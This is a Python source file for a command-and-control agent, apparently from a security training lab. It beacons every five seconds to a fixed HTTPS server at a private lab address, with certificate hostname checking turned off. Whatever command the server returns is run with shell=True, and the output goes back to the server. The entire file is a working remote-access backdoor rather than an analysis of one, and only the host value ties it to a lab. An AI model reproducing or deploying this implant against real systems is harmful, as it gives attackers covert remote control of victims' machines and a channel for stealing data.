import ssl, time, subprocess, http.client, sys
sys.path.insert(0, ".")
from seclab_codec import SecLabHTTPSCodec

SERVER_HOST = "10.10.50.10"
SERVER_PORT = 443
CERT_FILE   = "certificates/server.crt"
AGENT_ID    = "victim1"
INTERVAL    = 5
codec       = SecLabHTTPSCodec()

def make_conn():
    ctx = ssl.create_default_context(cafile=CERT_FILE)
    ctx.check_hostname = False
    return http.client.HTTPSConnection(SERVER_HOST, SERVER_PORT, context=ctx, timeout=10)

def post(path, body):
    conn = make_conn()
    conn.request("POST", path, body=body, headers={"Content-Length": str(len(body))})
    resp = conn.getresponse()
    data = resp.read()
    conn.close()
    return data

def beacon():
    payload = codec.encode(AGENT_ID.encode())
    resp = post("/beacon", payload)
    return codec.decode(resp).decode("utf-8")

def send_result(output):
    payload = codec.encode(f"{AGENT_ID}|{output}".encode())
    post("/result", payload)

print(f"[*] Agent {AGENT_ID} started. Beaconing every {INTERVAL}s")
while True:
    try:
        cmd = beacon()
        print(f"[>] Got: {cmd}")
        if cmd == "noop":
            pass
        elif cmd == "exit":
            break
        else:
            out = subprocess.run(cmd, shell=True,
                                 capture_output=True,
                                 text=True, timeout=30)
            result = out.stdout + out.stderr
            if not result:
                result = "[no output]"
            print(f"[<] Result: {result[:80]}")
            send_result(result)
    except Exception as e:
        print(f"[!] Error: {e}")
    time.sleep(INTERVAL)
